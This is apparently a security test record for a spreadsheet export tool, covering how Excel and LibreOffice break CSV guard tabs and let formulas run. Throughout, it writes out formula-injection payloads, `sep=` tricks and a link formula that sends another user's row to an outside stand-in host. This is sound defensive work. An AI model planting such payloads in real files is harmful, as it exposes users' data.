| Each of the other 73 characters, for example U+0085, U+200B, and U+FEFF | Stayed                | Stayed                                         |

- No character started a new row in a cell with one line. An `.xlsx` file on the way dropped none of the 103 characters after U+0000.
- **What stays can have another meaning.** `I`, a NUL, and `D-9` became `ID-9`. Excel ran `=CHAR(CODE("I"))` behind a NUL. `[clear]` behind a NUL became the clear token, and behind U+0001 it did so after an `.ods` file.
- **One rule covers each dropped character.** A text with a control character, U+FFFE, or U+FFFF leaves as `[read only]`. A tab and a line end do not count. The rule also covers U+007F to U+009F, which stayed. With this rule, an unedited export of 3,000 rows asked for no change after a save in Excel and after a save in LibreOffice. The same holds for an `.ods` file that LibreOffice wrote and read. For an `.ods` file in Excel, see the next section.

## A guard that becomes a space

Card S5-B1 measured this case with the same program versions and the same regional setting.

Both programs store the guard tab of an `.ods` file as a tab element. LibreOffice reads the element as a tab, and Excel reads it as a space. Excel also reads each tab of an XML Spreadsheet 2003 file (`.xml`) as a space. An `.xlsx`, `.xlsb`, or `.xls` file keeps the tab.

`guard-as-a-space/source.csv` is the export of three users. For `excel-ods.csv`, Excel saved the source as `.ods`, opened that file, and saved it as CSV UTF-8. An `.xml` file on the way gave the same bytes. For `libreoffice-ods-excel.csv`, LibreOffice wrote the `.ods` file. `⇥` is a tab in this table.

| Cell in the source   | `excel-ods.csv` | `libreoffice-ods-excel.csv` |
| -------------------- | --------------- | --------------------------- |
| `⇥004521`            | `␣004521`       | `␣004521`                   |
| `⇥␣=NOW()`           | `␣␣=NOW()`      | `␣␣=NOW()`                  |
| `⇥A⇥1`               | `␣A␣1`          | `␣A␣1`                      |
| `Blue␣`              | same            | `Blue`                      |
| `Eva␣␣Diaz⏎␣Kim Lee` | same            | `Eva␣Diaz⏎Kim Lee`          |
| `␣North`             | same            | same                        |

- **One rule reads each guard of these files.** The import removes one leading tab, or one leading space when the rest of the cell needs the guard. The export also guards a text that needs the guard behind spaces, for example `␣=NOW()`. So the import never takes a space of a stored value as the guard. A person who types one space before such a text loses that space.
- **The test.** An unedited export of 3,000 rows holds 63,000 cells. No cell asked for a change after one save or two saves of the CSV file in each program. The same holds with an `.xlsx`, `.xlsb`, or `.xls` file of Excel on the way. With an `.ods` or `.xml` file of Excel, 323 cells read as a new value or were refused. With an `.ods` file of LibreOffice, 1,459 cells did. Without the rule, 19,455 and 19,873 cells did.
- **The limit: white space of the value.** Excel changed white space of the value itself in each of those cells. The import cannot tell that from an edit. Excel turns each tab of a value into a space. When LibreOffice wrote the `.ods` file, Excel also drops these spaces:
  - A single space at the end of a cell with one line
  - The spaces at both ends of each line in a cell with more lines
  - All but one of two or more spaces in a row in such a cell
- **The limit: the option "Trim spaces".** With this option of its import dialog, LibreOffice removed the spaces at both ends of 605 cells of the same export. Then 526 cells read as a new value or were refused. No guard was lost. The option is off in the start state.
- **The limit: a second open.** The new CSV file holds a space in place of the tab. Excel opened that file again and converted each cell that is a number or an amount, for example `␣004521` to `4521` and `␣12345678.125` to `12345678.13`. Dates, `MAR1`, and formulas stayed. The import refuses the lost zeros and the short number form. It reads each other changed number as a new value.
- **The limit: a web page.** Excel saved the CSV file as a web page (`.htm`) and opened that file. The guard was gone. Excel wrote `004521` as `4521`, and it ran `=NOW()`.

The random files and the workbook files are not in the repository.

## A sign in every line

Card S5-B1 measured this case with the same program versions and the same regional setting.

LibreOffice finds the separators from the content. Its source code (`SfxObjectShell::DetectCsvSeparators` in version 26.8.1.1) counts eight signs outside quotes: comma, tab, `;`, `:`, `|`, space, `\`, and `/`. It takes each sign that stands equally often in every line, the header line too. The file then splits at each of them.

Both folders hold the same two users, in the units `/Students` and `/Staff`. Each row holds each of the five signs once.

| Folder                 | Header line                                                                                                              | Separators that LibreOffice took | After the save                                                                                                                       |
| ---------------------- | ------------------------------------------------------------------------------------------------------------------------ | -------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------ |
| `signs-in-every-line/` | With the labels `Parent/Guardian`, `Pickup: gate`, `Shirt\|Jacket`, `Shoes; boots`, and `Share\Folder` before their keys | `44/59/58/124/92/47`             | Five of six attributes of each user hold another value. `Homeroom` holds `Students`. No header is blank, so no row shows the damage. |
| `signs-below-header/`  | With the keys alone, for example `[School.Guardian]`                                                                     | `44`                             | The same bytes, also after the second save.                                                                                          |

- **One rule covers each sign.** A label with a tab, `;`, `:`, `|`, `\`, or `/` stays out of its header. Quotes around a header do not help, because LibreOffice removes them in the first save.
- A split at the spaces breaks `User ID` only when the comma splits too. The header match then refuses the file. A split at the spaces alone leaves the header line whole, so the import accepts the file. "A long line" shows that damage.
- **A person can bring the sign back.** An own column `Notes/Remarks` split the file at the next open in LibreOffice. Each value behind the unit moved by one column, and no header was blank. With the own column behind Checksum, the Checksum cell of each row held the value of an attribute. With the own column before Checksum, each row looked like an edited row. These files are not in the repository.

**A report follows the same rule.** The security review of card S5-W1 measured this case, and card S5-W1 repeated it with the same program versions and the same regional setting. Each row of a report holds one guard tab when each user has a sign-in time. The first form of the report guarded its headers too, so the header `2-step verification` put one tab into the header line.

| Report                                                                                                                | With a guard on each header                                                                                                        | With the rule                                                           |
| --------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------- |
| 1,000 users with a sign-in time, in the default columns                                                               | LibreOffice took comma and tab, `44/9`. `Last sign-in` was blank for each user, and the times stood in a column without a heading. | `44`. Each cell stayed the same in two saves.                           |
| Five such users, and one without a sign-in time. His name is `=HYPERLINK(B2&B3)`, so his row holds one guard tab too. | `44/9`. The guard was gone after one save. Excel then ran the formula, and its cell showed the addresses of two other users.       | `44`. Each cell stayed the same in two saves, and Excel ran no formula. |
| Five users in `/Staff`, with the label `Parent/Guardian`                                                              | LibreOffice took comma and `/`, `44/47`. `Organization unit` was blank, and the unit stood under `Parent`.                         | `44`. Each cell stayed the same in two saves.                           |

- **The rule.** No header of a report takes a guard. A label leaves as its key, for example `[Family.Contact]`, when it starts with `=`, `+`, `-`, `@`, `#`, or `sep=`. The same holds for a label with a tab, `;`, `:`, `|`, `\`, `/`, a line end, or a dropped character. Each other header shows the label of the grid, also `2-step verification`, and each of its spaces leaves as a no-break space (U+00A0).
- **The directive `sep=`.** Excel reads `sep=` at the start of the first header as a directive, and it ignores spaces and letter case there. It then splits each line at the tabs and not at the commas, so each guard is gone. The security review of card S5-W1 found this case. Five users had the first label `Sep = Student ID`, and one of them had the title `=HYPERLINK(B2&B3)`. Excel ran the title at the first open, and its cell showed the values of two other users. LibreOffice kept each cell of that file. With the key in place of the label, Excel ran no formula, also after two saves in LibreOffice.
  - The review tried 422 first headers, and the rule covers each one that Excel took. Card S5-W1 tried 1,436 other headers that the rule leaves unchanged, in 1,841 files, and Excel took none of them.
  - In a report with one column, the label `sep=~` made `~` the separator in both programs, and Excel dropped the header line.
- **The space.** LibreOffice counts a plain space, and it does not count a no-break space. An earlier form of the report had plain spaces in its header line. With five users and the columns Name and Primary email, each line held one space. LibreOffice then took comma and space, `44/32`. Each name stood in two cells, and each address stood under a wrong heading. With no-break spaces LibreOffice took the comma alone, `44`, and each cell stayed the same in two saves.
  - **Ordinary reports split.** The default columns split in the same way for 25 users in `/High School/Grade 9` without 2-step verification. Such a split needs two words in each name, so it damages small reports most. With two words in 95 % of all names, each name of a report has two words in 77 % of the reports with 5 users. The share is 28 % with 25 users, and below 0.01 % with 200 users.
  - **A formula ran after such a split.** The guard tab stands at the start of a cell, so it does not cover a formula behind a space. After one save, the row of the user `Sam =HYPERLINK(B2&B3)` was `⇥Sam,=HYPERLINK(B2&B3),sam.roe@example.org,Active`, and Excel ran the formula. `⇥` is the guard tab. The labels `␣=HYPERLINK(A2&A3)` and `Room =HYPERLINK(A2&A3)` ran in the same way. With no-break spaces, Excel ran none of the three.
- **The cost.**
  - A script or a lookup that types `Primary email` with a plain space does not find the header. The rule accepts this cost, because a plain space puts the values of an ordinary report under wrong headings. The headers of the edit file keep their plain spaces, because the import reads them.
  - A label that is a number, a date, or `true` takes no guard, so a save changes that header. Excel wrote `004521` as `4521`, `MAR1` as `1-Mar`, and `2026-12-24` as `12/24/2026`. No value of a user changed.
- **A report with one column.** Such a file holds no comma outside quotes, so LibreOffice splits it at another sign. In a report of 20 student IDs it took the guard tab, `9`, and the saved file held `4521` in place of `004521`. Since the export writes quotes around a guard tab, the first save keeps these IDs, and the second save damages them. In a report of 20 names it took the space, `32`, and each name stood in two cells. The export has no guard against this damage.
  - **A formula ran after such a save.** The saved file has another separator, so LibreOffice drops the quotes around a cell with a comma. Excel then splits the line at that comma. The security review of card S5-W1 found this case, and card S5-W1 repeated it. One of five users had the name `Lee,=HYPERLINK(A2&A3)`. After one save Excel ran the formula, and its cell showed the names of two other users. The label `Room,=HYPERLINK(A2&A3)` ran in the same way.
  - **The rule.** In a report with one column, a cell with a formula behind a comma leaves as `[read only]`. Such a label leaves as its key. With the rule, Excel ran no formula in both reports, also after two saves.
  - **The cost.** The reader of this report does not see that value. A report with a second column shows it.
  - **The accepted limit: plain arithmetic.** A value such as `x,-1+1` stays in the report, because the guard allows this form for phone numbers. After one save Excel showed `x` and `0`. Such a formula reads no other cell.
  - **The limit: a second save.** The rule covers one save in LibreOffice. The second open split the line at the comma and at the guard tab. After that save Excel ran the value `=HYPERLINK(A2&A3),x`. In a value with a comma, a formula behind a tab, `;`, `:`, `|`, a space, `\`, or `/` ran in the same way. The value with the `;` now leaves as `[read only]`. See "A formula behind a split".
- **The accepted limit: an older character set.** LibreOffice saved the label `ｓｅｐ＝x` as `sep=x` in Windows-1252, and Excel then ran the title. In US-ASCII it wrote each no-break space as a plain space. The next open in LibreOffice split the names again, and after that save Excel ran the formula behind a space. See "A look-alike character". The export has no guard against this limit.

These files are not in the repository.

## A long cell

Card S5-B1 and its security review measured this case with the same program versions and the same regional setting.

Excel counts the UTF-8 bytes and the UTF-16 units of a cell. LibreOffice counts the units of a line. An emoji has four bytes and two units, and `学` has three bytes and one unit. `cell-limits/` holds the cells of this table, except the third one.

| Cell                                        | Excel                                                 | LibreOffice                    |
| ------------------------------------------- | ----------------------------------------------------- | ------------------------------ |
| 32,768 bytes                                | same                                                  | same                           |
| 32,769 bytes                                | Blank                                                 | same                           |
| 32,759 units and more                       | Damaged, and the text behind the cut starts a new row | same                           |
| Two lines, and one of them has 16,367 units | same                                                  | same                           |
| Two lines, and one of them has 16,368 units | same                                                  | A line feed behind unit 16,367 |
| One line of 16,384 characters               | same                                                  | same                           |

- **What the damage does.** The row gets another checksum. Sync changes then reads the row as edited, and it writes each old value of the file back.
- **A new row can name another user.** In the review, the cell behind a long cell held the User ID of a user outside the export. A later cell held `SUSPENDED`. Each value had one line.
- **One rule covers each of these cells.** An attribute cell leaves as `[read only]` above 16,384 characters or above 32,768 bytes. The same holds for a cell with two or more lines when one line has more than 16,367 units. The guard tab counts. A cell within these limits never has 32,759 units. The design names the limit of 16,384 characters only.
- **The test.** 4,023 users held texts and lists close to each limit, for example of `学`, emoji, quotes, and line feeds. The rule left 862 of these cells editable. None of them changed in a save in Excel and in two saves in LibreOffice. These files are not in the repository.
- **The limit: a long header.** Excel saves a header above 32,768 bytes blank. That needs a display name of more than 10,000 characters, and the user contract allows 200.
- **A report cell has a wider limit.** No import reads a report, so its rule covers only the cells that Excel cuts. A report cell above 32,758 units, with its guard, leaves as `[read only]`. The security review of card S5-W1 found the reason, and card S5-W1 repeated it. A list of 70 values repeated `x,=HYPERLINK(B2&B3),`, with 500 characters in each value. Excel cut the cell at the first open, and it ran the formulas behind the cut. With the rule it ran none.
  - **The cost.** The reader does not see such a list. Google allows 50 values of 500 characters. They pass the limit only with characters of two units, such as emoji, and only when Google counts an emoji as one character. Nobody measured how Google counts.
  - **The limit: a cell with two or more lines.** LibreOffice adds a line feed to a line with 16,368 units or more. A list of 32,757 units held one line end, so the save made it longer. Excel then cut the cell, and it ran a formula of the next cell.

## A long line

The security review of card S5-B1 measured this case with the same program versions and the same regional setting.

LibreOffice cuts each line at 65,534 bytes before it counts the signs of "A sign in every line". The parts of a longer line hold other counts of commas. The space can then win alone.

The review exported three users. One of them had five attributes with 16,000 letters each. This table shows the two other users.

| User     | Exported            | After a plain save in LibreOffice |
| -------- | ------------------- | --------------------------------- |
| Leo Diaz | `Room 0012 North`   | `Room 12 North`                   |
| Leo Diaz | `+44 020 7946 0958` | `+44 20 7946 0958`                |
| Mia Chen | `Room 0044 South`   | `Room 44 South`                   |
| Mia Chen | `+44 020 7946 0321` | `+44 20 7946 0321`                |

- **What the damage does.** The header line stays whole, so the import reads each changed number as a new value of another user. Excel kept each value.
- **One rule covers each row.** No line of a row has more than 65,534 UTF-8 bytes, with its quotes, separators, and guards. While a line is longer, the longest attribute cell of the row leaves as `[read only]`. The checksum covers the cells as the file holds them. The same rule has a second limit, in UTF-16 units. See "A long line at a semicolon".
- **A line is a line of text.** A list ends a line after each value, so a row with long lists can hold more bytes. The review exported 14 users with 40 long cells each, with lists and quotes. With this rule, each cell and each checksum survived two saves in LibreOffice. A lone carriage return ends a line too. In the security review of card S5-W1, a row of 76,103 bytes with a carriage return in the name kept the comma, and no cell of another user changed.
- **The header line follows the same limit.** Its longest labels leave as their keys while the line is longer. See "A long line at a semicolon". The line cut card tested three edit files with a header line of 66,379 to 86,079 bytes. LibreOffice took comma and space, `44/32`, for each of them without the rule, and the comma, `44`, with the rule. The keys of 100 attributes alone stay below the limit of bytes.
- **A save in Excel makes a line longer when the file lacks its quotes.** Excel writes quotes around each cell with a tab, and the export wrote none there. An edit file of three users had a line of 65,476 bytes, and 65,572 bytes after such a save. LibreOffice then took the space, `32`, and its save changed 151 cells. The header match accepts the header of such a file, but the CSV reader of the app refuses the file with `malformed-quote`. After a third save, in Excel, the reader and the header match accepted the file. A report with a line of 65,534 bytes split in the same way, and Excel then ran a formula. LibreOffice alone changed neither file.
  - **The rule.** The export writes these quotes itself, and the limit counts them. So a save in Excel adds no byte to a line.
  - **The test.** The file guard card exported 25 files of three users, each with a line of 65,438 to 65,534 bytes. Excel saved each file, and then LibreOffice did. LibreOffice also saved each export itself. It took the comma, `44`, and each cell of the 25 files stayed the same. Without the rule, LibreOffice took comma and space, `44/32`, for two files of this kind, and 774 cells changed. The header match refuses these two files.
- **A report follows the same rule.** The security review of card S5-W1 found this case, and card S5-W1 repeated it. One user had a list of 50 values, with at most 500 characters in each value. His line had 69,154 bytes, and LibreOffice took the space as the only separator. After one save Excel ran a formula in the title of that user, and its cell showed the addresses of two other users. With the rule, LibreOffice took the comma, `44`. Excel ran no formula, also after two saves.
  - **The cost.** A report shows `[read only]` for a list whose line is too long, for example 50 values of 500 `学`.
  - **The header line of a report.** In that review, a report of 103 columns had a header line of 77,905 bytes, from labels of 200 characters. LibreOffice took the space, `32`. After that save Excel ran a formula, and its cell was blank. The rule for the header line now keeps such a line within the limit. The line cut card did not repeat this split. LibreOffice took the comma for its two reports with 79,225 bytes in the header line, also without the rule.

## A long line at a semicolon

The security review of the file guard card found this case. The line cut card measured it with the same version of Excel and the same regional setting.

In a Windows region with `;` as its list separator, Excel reads a line of the file as one cell, up to the first `;`. Excel keeps 32,759 UTF-16 units of a cell. It drops the next unit, and it puts the rest into a new row. The guard tab of a value stands in front of the cut, so a formula behind the cut runs.

The real export steps wrote each file from made-up rows, and a script moved a planted value to the cut. Excel opened a copy with `sep=;` as its first line. That line splits a file at `;` without a change of the Windows settings.

| File                   | What fills the line                                         | Longest line | Without the rules, Excel ran                                                                                                          | With the rules |
| ---------------------- | ----------------------------------------------------------- | ------------ | ------------------------------------------------------------------------------------------------------------------------------------- | -------------- |
| Report                 | Two lists                                                   | 32,802 units | `=A4&A7`, with the lines of two other users, and `=HYPERLINK("https://example.org/?"&A4)`, with the line of another user in that link | No formula     |
| Edit file              | 70 texts                                                    | 32,827 units | `=A4&A7`, with the lines of two other users                                                                                           | No formula     |
| Report                 | A name with two line ends in the first column, and 70 texts | 28,961 units | `=A4&A7`, with the lines of two other users                                                                                           | No formula     |
| Report                 | A list with line ends in the first column, and 70 texts     | 12,870 units | `=A4&A7`, with the lines of two other users                                                                                           | No formula     |
| Report                 | A name, a unit path, a department, and a title              | 32,817 units | `=A4&A7`, with the lines of two other users                                                                                           | No formula     |
| Report                 | The labels of the header line                               | 32,851 units | `=A4&A7`, with the lines of two other users                                                                                           | No formula     |
| Each of the four files | `Room;` in one row, and ordinary short rows behind it       | 533 units    | `=A4&A7`, with the lines of two other users or devices                                                                                | No formula     |

- **One rule covers each row of both user files.** No line of a row has more than 32,758 units, with its quotes, separators, and guards. The limit of 65,534 bytes stays. While a line is longer, the longest attribute cell of the row leaves as `[read only]`. A line that fits keeps each byte. Both limits hold together: when a cell with line ends leaves, the lines around it join, so the rule runs again.
- **The first cell counts whole.** Excel reads over a line end in the quotes of the first cell. So its cell can pass the limit when each line of the file is shorter.
- **A report also gives its other cells.** The ten fixed columns of a report have up to 33,122 units, because an emoji and a doubled quote count twice. No import reads a report, so its longest fixed cell leaves after the attribute cells. The fixed cells of the edit file have at most 16,940 units, so none of them leaves.
- **The header line gives its longest labels.** No header takes a guard, so Excel ran a label behind the cut. While the header line is longer than one of the two limits, its longest label leaves as its key, for example `[Info.Room]`. The import still matches each key. Google allows 100 attributes in an account, and the user contract checks that number for each category only. Without the rule, the header line of the edit file has up to 80,779 units with 100 attributes, and the header line of a report has up to 80,712. In the edit file Excel ran no label, because the key stands behind each one. Only a person who edits the attribute categories in Google can plant a label.
- **The keys alone can pass the limit of units.** The keys of 100 attributes give a header line of up to 40,479 units in the edit file and 40,512 in a report. Excel ran nothing behind the cut of 36 such lines. In ten of them, a `-` stood directly behind the cut. A key holds only letters, digits, `_`, `-`, and one `.`, and a `]` stands behind it.
- **A value that ends with `;` leaves as `[read only]` in all four files.** The file holds `Room;` as `"Room;"`. At `;`, the closing quote opens a new quoted cell. Excel reads the next rows into that cell, up to the next quote, and it cuts the cell too. So no limit of a line helps. The test held five files of each kind. `Room;` stood in a text with no quote, one quote, or two quotes behind it, in a name or a model, and in a unit path. "A formula behind a split" holds the rule and its cost.
- **Each other character behind the `;` keeps the rows apart.** Excel opened a row for each character up to U+FFFF: alone, twice, and with a quote behind it. No row took the next one. So `Mon; Tue` and `Room 4; ` with a space at its end stay. A NUL opens a quote, because Excel drops it. No file holds a NUL, because the database stores none.
- **The rules change no other value.** 2,000 random users and 2,000 random devices with ordinary values gave the same four files with the rules and without them. In a second set, some values ended with a `;`. There only these cells and the checksums of their rows changed.
- **The cost.** A user with more than 32,758 units in one line loses the longest values in the file. The file shows `[read only]` for them, and the import never writes that text. An edit file reaches the limit with 66 texts of 500 characters. In a report, one list of 50 values with 500 characters fits, and two such lists do not.
- **What a unit is.** An emoji has two units. Excel cut a file with a byte order mark behind 32,759 units, for letters of one to four bytes, and it kept each cell of 32,758 units. The byte order mark counts as no unit of the header line. With `sep=;` as its first line, Excel reads the file as Windows-1252. Each byte then counts as one unit, so the files of the table hold ASCII only.
- **The limit: a device file.** No limit of a line covers a device file. The device contract allows 4,096 characters for the asset tag, the location, the user, and the notes. A line then has up to 42,418 units, and Excel ran a formula in the edit file and in the report. Google [allows](https://developers.google.com/workspace/admin/directory/reference/rest/v1/chromeosdevices) 100 characters for the user, 200 for the location, and 500 for the notes. It names no limit for the asset tag. With an asset tag of 4,096 characters, such a line has at most 19,442 units.
- **The limit: the file of rejected device rows.** Nobody measured a long line of this file. Its cells come from the file of the person who uploads it, with up to 16,384 characters in each cell. So its line can pass the limit.

## An export after a plain save

Card S5-B1 exported these users with each rule of this record. Each program opened the file in its start state and saved it as CSV UTF-8. Excel saved the random users and the numbers twice, and LibreOffice did the same. Each program also saved the file of the other one with the random users.

| Export                                                                                                                              | Users  | Cells     |
| ----------------------------------------------------------------------------------------------------------------------------------- | ------ | --------- |
| Random values of each type, with cells at each limit, two sets                                                                      | 8,000  | 168,000   |
| Each character up to U+FFFF, and each assigned one up to U+1FBFF: alone, first, and last in a text, a list, a unit path, and a name | 92,357 | 1,108,284 |
| Numbers, 14,374 of them without a guard, with each count of digits and of zeros after the point                                     | 728    | 14,547    |

No cell asked for a change, no checksum differed, and no file held a new row. These files are not in the repository.

## Not proven

- A plain open in a Windows region with a semicolon as list separator. "A formula behind a split" tested that split with the text import, also with a decimal comma. "A long line at a semicolon" tested it with `sep=;` as the first line of a copy.
- Another regional setting, for example month names of another language. Only the text import ran with a decimal comma.
- A Mac, Google Sheets, Excel for the web, and each other version of both programs.
- A person who types in the window. The test set the edited cell through the automation interface.
- The notice that Excel shows before it converts a CSV file. Microsoft says that it [shows by default](https://support.microsoft.com/en-us/excel/data-import-and-analysis-options-in-excel). A hidden run shows no notice.
- The window of the LibreOffice import dialog, and a choice that a person saved there before.
